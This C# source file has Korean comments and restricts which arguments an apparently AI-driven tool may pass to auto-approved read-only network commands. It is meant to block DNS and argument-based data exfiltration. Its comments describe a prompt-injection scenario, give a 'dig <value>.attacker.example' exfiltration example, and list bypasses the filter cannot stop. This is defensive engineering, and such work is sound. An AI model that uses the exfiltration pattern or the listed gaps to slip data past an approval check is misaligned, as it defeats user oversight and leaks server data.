// 자동 승인된 명령의 인자가 데이터를 밖으로 실어 나르는 길을 좁힌다 — 이름 조회 대상(DNS) · 길고 뜻 없는 문자열
using System;
using System.Collections.Generic;
using System.Linq;
using System.Net;
using System.Net.Sockets;
using System.Text.RegularExpressions;

namespace Nubis;

public static partial class ReadOnlyCommands
{
    // 명령의 인자도 밖으로 나가는 데이터다. 침해된 서버의 출력에 심은 지시에 속은 Claude 가 다른 서버에서 읽은 값을
    //   ① dig <값>.공격자.example 처럼 조회할 이름에 싣거나  ② grep <값> /var/log/syslog 처럼 공격자 서버로 가는 명령 글자에 실으면
    // "서버를 바꾸지 않는 조회" 라도 유출이 된다. ①은 대상을 정해진 것으로 제한해 막고, ②는 길이와 모양으로 한 번에 실을 수 있는 양을 줄인다
    // (완전히 막지는 못한다: 짧은 낱말 · 공인 IPv4 숫자 · 여러 번 나눠 보내기 — 남는 한계는 docs/guide 에 적었다).

    // ================================================================ 이름 조회 · 접속 대상

    [ThreadStatic] private static HashSet<string>? _knownHosts;

    private static readonly Regex HostNameRx = new(@"^[A-Za-z0-9_](?:[A-Za-z0-9_.-]*[A-Za-z0-9_])?\z", ReadOpts);
    private static readonly Regex Ipv4Rx = new(@"^(?:(?:25[0-5]|2[0-4][0-9]|1[0-9][0-9]|[1-9]?[0-9])\.){3}(?:25[0-5]|2[0-4][0-9]|1[0-9][0-9]|[1-9]?[0-9])\z", ReadOpts);
    private static readonly Regex Ipv6CharsRx = new(@"^[0-9A-Fa-f:.]+\z", ReadOpts);

    private static HashSet<string>? KnownHostSet(IEnumerable<string>? hosts) =>
        hosts?.Select(h => h.Trim()).Where(h => h.Length > 0 && (HostNameRx.IsMatch(h) || IsIpLiteral(h))).Select(CanonicalHost).ToHashSet(StringComparer.OrdinalIgnoreCase);

    /// <summary>IPv6 는 같은 주소를 여러 모양으로 쓸 수 있다 (2001:DB8:0::7 = 2001:db8::7) → 한 모양으로</summary>
    private static string CanonicalHost(string x) => x.Contains(':') && IsIpLiteral(x) ? IPAddress.Parse(x).ToString() : x;

    private static bool IsKnownHost(string x) => _knownHosts?.Contains(CanonicalHost(x)) == true;

    /// <summary>IP 리터럴 (점 네 자리 IPv4 · 영역 지정 없는 IPv6). 1 · 0x7f.1 처럼 줄여 쓴 IPv4 는 아니다</summary>
    private static bool IsIpLiteral(string x) =>
        Ipv4Rx.IsMatch(x) || (x.Contains(':') && Ipv6CharsRx.IsMatch(x) && IPAddress.TryParse(x, out var ip) && ip.AddressFamily == AddressFamily.InterNetworkV6);

    /// <summary>
    /// 이름을 풀거나 패킷을 보내도 되는 대상: IPv4 리터럴 · ::1 · localhost · 등록된 호스트의 주소와 같은 것. 임의 도메인 이름은 승인 창으로.
    /// 그 밖의 IPv6 도 승인 창으로 — 주소 뒤쪽 64비트는 받는 쪽이 마음대로 정할 수 있어 값을 싣는 자리가 되고(역방향 조회 dig -x 는 그 대역의 DNS 서버로 간다),
    /// IPv6 연결이 없는 서버에서도 질의는 나간다
    /// </summary>
    private static bool NetTargetOk(string x) =>
        Ipv4Rx.IsMatch(x) || x.Equals("localhost", StringComparison.OrdinalIgnoreCase) || CanonicalHost(x) == "::1" || IsKnownHost(x);

    private static readonly HashSet<string> DnsTypes = new(StringComparer.OrdinalIgnoreCase)
    {
        "a", "aaaa", "any", "ns", "soa", "mx", "txt", "ptr", "srv", "cname", "caa", "ds", "dnskey", "rrsig", "nsec", "nsec3", "naptr", "tlsa", "sshfp",
        "svcb", "https", "spf", "in", "ch", "hs",
    };

    /// <summary>dig 의 + 옵션: 출력 · 재시도 조절만. +domain= · +ednsopt= · +subnet= 처럼 이름 · 데이터를 덧붙이는 것은 뺐다</summary>
    private static readonly Regex DigPlusRx = new(
        @"^\+(?:(?:no)?(?:short|all|answer|authority|additional|question|comments|stats|cmd|trace|tcp|vc|recurse|rec|ttlid|ttlunits|identify|multiline|dnssec|edns|nssearch|qr|crypto|search)" +
        @"|(?:time|timeout|tries|retry|bufsize)=[0-9]{1,4})\z", ReadOpts);

    /// <summary>dig: 조회 대상은 NetTargetOk 이고 하나만 (dig 는 이름 · -x · -q 를 여러 번 받는다). @서버 · -f(파일) · -k/-y(TSIG 키) 등 모르는 옵션은 거부</summary>
    private static bool ShDigOk(List<string> a)
    {
        var targets = 0;
        for (var i = 0; i < a.Count; i++)
        {
            var x = a[i];
            if (x[0] == '+') { if (!DigPlusRx.IsMatch(x)) return false; continue; }
            if (x[0] != '-') { if (DnsTypes.Contains(x)) continue; if (!NetTargetOk(x)) return false; targets++; continue; }
            if (x is "-4" or "-6" or "-r" or "-u" or "-v" or "-h") continue;
            if (x.Length < 2 || "xqtcpb".IndexOf(x[1]) < 0) return false;
            var val = x.Length > 2 ? x[2..] : At(a, ++i);
            var ok = x[1] switch
            {
                'x' or 'b' => IsIpLiteral(val) && NetTargetOk(val),
                'q' => NetTargetOk(val),
                'p' => PositiveAtMost(val, 65535),
                _ => DnsTypes.Contains(val),   // -t · -c
            };
            if (!ok) return false;
            if (x[1] is 'x' or 'q') targets++;
        }
        return targets <= 1;
    }

    /// <summary>
    /// getent -s 의 이름 서비스 (앞에 표이름: 가능). glibc 는 libnss_이름.so 를 여는데 이름의 / 를 거르지 않아 -s a/b 는 현재 폴더의 라이브러리를 실행한다.
    /// hesiod 는 어떤 표든 이름을 DNS 로 물어서 뺐다
    /// </summary>
    private static readonly Regex NssServiceRx = new(
        @"^(?:[a-z]+:)?(?:files|compat|db|dns|sss|systemd|ldap|nis|nisplus|winbind|wins|myhostname|mymachines|resolve|altfiles|extrausers|cache|mdns[46]?(?:_minimal)?)\z", ReadOpts);

    /// <summary>getent: 비밀번호 해시 표는 거부, hosts · ahosts* · networks 는 이름을 DNS 로 푼다 → 대상은 NetTargetOk 만. words 는 표 이름과 찾을 이름들</summary>
    private static bool ShGetentOk(List<string> a, List<string> words)
    {
        if (!OptionValues(a, "s", "", "service").All(NssServiceRx.IsMatch)) return false;
        if (a.Any(x => x.Equals("shadow", StringComparison.OrdinalIgnoreCase) || x.Equals("gshadow", StringComparison.OrdinalIgnoreCase))) return false;
        bool ResolvesNames(string x) => x is "hosts" or "ahosts" or "ahostsv4" or "ahostsv6" or "networks";
        return !words.Any(ResolvesNames) || words.All(x => ResolvesNames(x) || NetTargetOk(x));
    }

    /// <summary>lsof -i [프로토콜]@호스트[:포트]: 호스트 이름을 푼다</summary>
    private static bool ShLsofTargetsOk(List<string> a) => a.All(x =>
    {
        var at = x.IndexOf('@');
        return at < 0 || SocketHostOk(x[(at + 1)..]);
    });

    private static readonly char[] SsBreaks = { ' ', '\t', '(', ')', '=', '!', '<', '>', '&', '|' };
    private static readonly HashSet<string> SsOperators = new(StringComparer.Ordinal) { "eq", "ne", "neq", "le", "leq", "ge", "geq", "lt", "gt" };
    private static readonly HashSet<string> SsKeywords = new(StringComparer.Ordinal)
    {
        "and", "or", "not", "autobound", "dst", "src", "sport", "dport", "dev", "fwmark", "cgroup", "state", "exclude",
    };

    private static readonly Regex SsPortRx = new(@"^:?[A-Za-z0-9_*-]+\z", ReadOpts);
    private static readonly Regex SsDevRx = new(@"^[A-Za-z0-9_-]+(?:\.[0-9]+)?\z", ReadOpts);
    private static readonly Regex SsMarkRx = new(@"^[0-9A-Fa-fx/]+\z", ReadOpts);
    private static readonly Regex SsStateRx = new(@"^[a-z0-9-]+\z", ReadOpts);

    /// <summary>
    /// ss 의 필터: 예약어가 아닌 낱말은 문법 위치와 상관없이 호스트로 읽혀 이름을 푼다 → 예약어 · 그 값(포트 · 장치 · 상태)이거나 SocketHostOk 인 낱말만.
    /// 모르는 낱말은 거부한다 (점이 든 낱말만 골라 보면 주소 뒤에 붙인 이름을 놓친다)
    /// </summary>
    private static bool ShSsTargetsOk(List<string> words)
    {
        var key = "";
        foreach (var w in string.Join(' ', words).Split(SsBreaks, StringSplitOptions.RemoveEmptyEntries))
        {
            if (SsOperators.Contains(w)) continue;
            if (SsKeywords.Contains(w)) { key = w; continue; }
            var ok = key switch
            {
                "sport" or "dport" => SsPortRx.IsMatch(w),
                "dev" => SsDevRx.IsMatch(w),
                "fwmark" => SsMarkRx.IsMatch(w),
                "cgroup" => SocketPathOk(w),
                "state" or "exclude" => SsStateRx.IsMatch(w),
                _ => w[0] == '/' ? SocketPathOk(w) : SocketHostOk(w),
            };
            if (!ok) return false;
            key = "";
        }
        return true;
    }

    private static readonly Regex SocketPathRx = new(@"^/[A-Za-z0-9_./*@-]*\z", ReadOpts);

    /// <summary>
    /// 유닉스 소켓 · cgroup 경로 (src /run/docker.sock). ss 가 유닉스 소켓으로 읽지 않으면 경로 전체를 DNS 로 묻는다 →
    /// 마지막 점 뒤가 있을 수 없는 최상위 도메인(/ 가 들었거나 sock · service 등)이라 남의 네임서버에 닿지 않는 것만
    /// </summary>
    private static bool SocketPathOk(string p)
    {
        if (!SocketPathRx.IsMatch(p)) return false;
        var last = p[(p.LastIndexOf('.') + 1)..];
        return last.Contains('/') || last is "sock" or "socket" or "service" or "slice" or "scope";
    }

    private static readonly Regex SocketHostRx = new(
        @"^(?:\[(?<h>[^\[\]]*)\]|(?<h>[^:/\[\]]*))(?:/(?<n>[0-9.]+))?(?::[A-Za-z0-9_,*-]*)?\z", ReadOpts);

    /// <summary>
    /// 낱말 전체가 주소[/길이][:포트] · [IPv6][/길이][:포트] 이고 주소가 IP 이거나 NetTargetOk (비었거나 * 면 조건 없음).
    /// 앞부분만 보면 안 된다: 길이나 포트가 아닌 것이 붙으면(10.0.0.5/이름 · 10.0.0.5:이름:80) ss 는 낱말 전체를 DNS 로 묻는다.
    /// 이 서버의 소켓을 고르는 필터라 IP 는 밖으로 나가지 않는다 → IPv6 도 허용
    /// </summary>
    private static bool SocketHostOk(string s)
    {
        if (IsIpLiteral(s)) return true;
        var m = SocketHostRx.Match(s);
        if (!m.Success) return false;
        var (host, size) = (m.Groups["h"].Value, m.Groups["n"].Value);
        if (IsIpLiteral(host)) return size.Length == 0 || PositiveAtMost(size, 128) || size == "0" || Ipv4Rx.IsMatch(size);
        return size.Length == 0 && !s.Contains('/') && (host.Length == 0 || host == "*" || NetTargetOk(host));
    }

    private static readonly HashSet<string> PsDnsSwitches = new(StringComparer.Ordinal)
    {
        "dnsonly", "cacheonly", "nohostsfile", "dnssecok", "dnsseccd", "norecursion", "quicktimeout", "tcponly", "noidn",
        "llmnrnetbiosonly", "llmnrfallback", "llmnronly", "netbiosfallback",
    };

    /// <summary>Resolve-DnsName: -Name(첫 위치 인자, 쉼표 목록 포함)은 NetTargetOk 만, -Type(둘째)은 레코드 형식만. 모르는 매개변수 · 약어는 거부</summary>
    private static bool PsResolveDnsOk(List<PsTok> args, out string reason)
    {
        reason = "";
        var positional = 0;
        for (var k = 0; k < args.Count; k++)
        {
            var name = "";
            var val = args[k].Text;
            if (args[k].Kind == PsKind.Word && PsParamName(val, out var p))
            {
                var colon = val.IndexOf(':');
                if (PsDnsSwitches.Contains(p) && colon < 0) continue;
                if (p is not ("name" or "type" or "erroraction" or "ea")) { reason = $"Resolve-DnsName 의 허용되지 않는 매개변수 {val}"; return false; }
                name = p;
                if (colon >= 0) val = val[(colon + 1)..];
                else if (k + 1 < args.Count) val = args[++k].Text;
                else { reason = "Resolve-DnsName 매개변수에 값이 없음"; return false; }
            }
            else name = ++positional == 1 ? "name" : "type";
            if (name is "erroraction" or "ea") continue;
            while (true)
            {
                if (name == "name" ? !NetTargetOk(val) : !DnsTypes.Contains(val))
                { reason = $"조회 대상은 IPv4 · localhost · 등록된 호스트 주소만 (임의 이름 · IPv6 주소는 DNS 로 값이 나갈 수 있음): {val}"; return false; }
                if (k + 2 >= args.Count || args[k + 1].Kind != PsKind.Comma) break;
                k += 2;
                val = args[k].Text;
            }
        }
        return true;
    }

    // ================================================================ 인자로 나가는 글자의 양 · 뜻 없는 문자열 (인코딩한 값)

    /// <summary>자동 승인하는 명령의 길이 상한. 점검 명령 여럿을 이어도 보통 이 안이다</summary>
    internal const int MaxAutoApproveLength = 200;

    /// <summary>
    /// 인자의 영숫자(옵션 이름 포함, 허용 목록의 명령 · cmdlet · WMI 클래스 이름과 등록된 호스트 주소 제외) 합의 상한.
    /// 모양 검사는 인코딩을 바꾸거나 잘게 끊으면 지나가므로, 어떻게 끊어도 한 명령에 실리는 양이 이 안이 되게 한다. 흔한 점검 명령은 85자를 넘지 않는다
    /// </summary>
    internal const int MaxArgumentText = 100;

    /// <summary>PowerShell 은 속성 · 채널 이름이 길다 (Select-Object Caption,Version,BuildNumber,LastBootUpTime,FreePhysicalMemory …)</summary>
    internal const int MaxArgumentTextPs = 140;

    private const int MaxWordLength = 80;   // 가장 긴 이벤트 로그 이름(71자)이 들어간다. 쉼표 목록은 항목마다
    private const int MaxRunLength = 24;    // 구분자 없이 이어진 영숫자
    private const int MaxCamelRunLength = 40;

    /// <summary>대문자로 낱말이 나뉘는 이름 (AntivirusSignatureLastUpdated · NumberOfLogicalProcessors) — 속성 · 채널 이름은 24자를 넘기도 한다</summary>
    private static readonly Regex CamelRunRx = new(@"^(?:[A-Z]{1,4}[a-z]+){2,}\z", ReadOpts);

    /// <summary>사용자:비밀번호@ 가 든 주소 (postgres://admin:pw@10.0.3.7/prod)</summary>
    private static readonly Regex UrlCredentialRx = new(@"://[^/@\s:]*:[^/@\s]+@", ReadOpts);

    /// <summary>허용 목록에 있는 이름 그대로인 낱말 — 데이터가 아니다</summary>
    private static bool IsVocabulary(string w, CommandShell shell) => shell switch
    {
        CommandShell.Sh => w == "sudo" || ShSimple.Contains(w) || ShSubcommands.Contains(w),
        CommandShell.PowerShell => PsResolve(w) != null || WinNative.Contains(w) || PsWmiClasses.Contains(w),
        _ => WinNative.Contains(w) || CmdBuiltins.Contains(w),
    };

    /// <summary>
    /// 공백으로 나눈 낱말 하나가 너무 길거나 인코딩한 값(base64 · 16진수 · 액세스 키 · IPv6 주소에 실은 값)처럼 보인다, 또는 인자 글자가 모두 합쳐 너무 많다.
    /// 로그 경로 · 파드 이름 · 이벤트 로그 이름처럼 구분자로 나뉘고 읽을 수 있는 낱말은 걸리지 않게 조각 단위로 본다. 등록된 호스트 주소는 제외
    /// </summary>
    private static bool CarriesData(string command, CommandShell shell, out string reason)
    {
        reason = "";
        var total = 0;
        foreach (var (text, _) in TokensWithQuote(command, shell == CommandShell.Cmd ? DoubleQuoteOnly : BothQuotes))
            foreach (var part in text.Split(new[] { ' ', '\t' }, StringSplitOptions.RemoveEmptyEntries))
            {
                var w = part.Trim(';', '|', '&');
                if (IsVocabulary(w, shell) || IsKnownHost(w)) continue;
                if (IsOpaqueWord(shell == CommandShell.Sh ? WithoutLongKinds(w) : w)) { reason = $"길거나 인코딩한 값처럼 보이는 낱말: {w}"; return true; }
                total += w.Count(char.IsAsciiLetterOrDigit);
            }
        var max = shell == CommandShell.PowerShell ? MaxArgumentTextPs : MaxArgumentText;
        if (total <= max) return false;
        reason = $"인자 글자가 너무 많음 (영숫자 {total}자, 자동 승인은 {max}자까지)";
        return true;
    }

    /// <summary>
    /// 구분자 없이 24자 이상 이어지는 쿠버네티스 내장 리소스 종류 (단수 · 복수). 웹훅 설정처럼 짧은 이름이 없는 것도 있다.
    /// 허용 목록의 이름이라 모양 검사에서만 빼고, 인자 글자 수에는 그대로 센다
    /// </summary>
    private static readonly HashSet<string> KubectlLongKinds = new(StringComparer.Ordinal)
    {
        "validatingwebhookconfiguration", "validatingwebhookconfigurations", "mutatingwebhookconfiguration", "mutatingwebhookconfigurations",
        "validatingadmissionpolicy", "validatingadmissionpolicies", "validatingadmissionpolicybinding", "validatingadmissionpolicybindings",
        "mutatingadmissionpolicies", "mutatingadmissionpolicybinding", "mutatingadmissionpolicybindings",
        "customresourcedefinition", "customresourcedefinitions", "certificatesigningrequest", "certificatesigningrequests",
        "horizontalpodautoscalers", "prioritylevelconfiguration", "prioritylevelconfigurations", "storageversionmigrations",
    };

    /// <summary>쉼표 목록의 항목마다 맨 앞의 긴 리소스 종류를 뗀 낱말 (종류 · 종류/이름 · 종류.그룹) — 이름과 나머지 글자는 그대로 검사한다</summary>
    private static string WithoutLongKinds(string w)
    {
        if (w.Length < MaxRunLength) return w;
        return string.Join(',', w.Split(',').Select(item =>
        {
            var end = item.IndexOfAny(new[] { '/', '.' });
            var kind = end < 0 ? item : item[..end];
            return KubectlLongKinds.Contains(kind) ? item[kind.Length..] : item;
        }));
    }

    private static bool IsOpaqueWord(string w)
    {
        if ((w.Length > MaxWordLength && w.Split(',').Any(x => x.Length > MaxWordLength)) || UrlCredentialRx.IsMatch(w)) return true;
        if (w.Length < 20) return false;
        int alnum = 0, digits = 0, alnumFlips = 0;       // 영숫자만 이어진 조각
        int b64 = 0, b64Flips = 0;                       // 영숫자 + / = 로 이어진 조각
        bool upper = false, lower = false, digit = false; //   그 안에 대문자 · 소문자 · 숫자가 있나
        int hex = 0, colons = 0;                         // 16진 숫자와 - : 로 이어진 조각 (UUID · 지문 · IPv6 주소)
        var flips = 0;                                   // 낱말 전체의 글자 ↔ 숫자 바뀜
        for (var i = 0; i < w.Length; i++)
        {
            var c = w[i];
            var isAlnum = char.IsAsciiLetterOrDigit(c);
            var flip = isAlnum && i > 0 && char.IsAsciiLetterOrDigit(w[i - 1]) && char.IsAsciiDigit(c) != char.IsAsciiDigit(w[i - 1]);
            if (flip) { flips++; alnumFlips++; b64Flips++; }
            if (isAlnum) { alnum++; if (char.IsAsciiDigit(c)) digits++; }
            else { alnum = 0; digits = 0; alnumFlips = 0; }
            if (isAlnum || c is '+' or '/' or '=')
            {
                b64++;
                upper |= char.IsAsciiLetterUpper(c); lower |= char.IsAsciiLetterLower(c); digit |= char.IsAsciiDigit(c);
            }
            else { b64 = 0; b64Flips = 0; upper = lower = digit = false; }
            if (char.IsAsciiHexDigit(c)) hex++; else if (c == ':') colons++; else if (c != '-') hex = colons = 0;
            if (alnum >= 20 && (alnumFlips >= 2 || digits == alnum)) return true;
            if (b64 >= 32 && (b64Flips >= 6 || (upper && lower && digit && w[0] != '/'))) return true;   // / 로 시작하면 경로 (/opt/App1/logs/…)
            if (hex >= 32 || (hex >= 20 && colons >= 3) || flips >= 16) return true;
        }
        return AlnumRunRx.Matches(w).Any(m => m.Length >= MaxCamelRunLength || (m.Length >= MaxRunLength && !CamelRunRx.IsMatch(m.Value)));
    }

    private static readonly Regex AlnumRunRx = new("[A-Za-z0-9]+", ReadOpts);
}
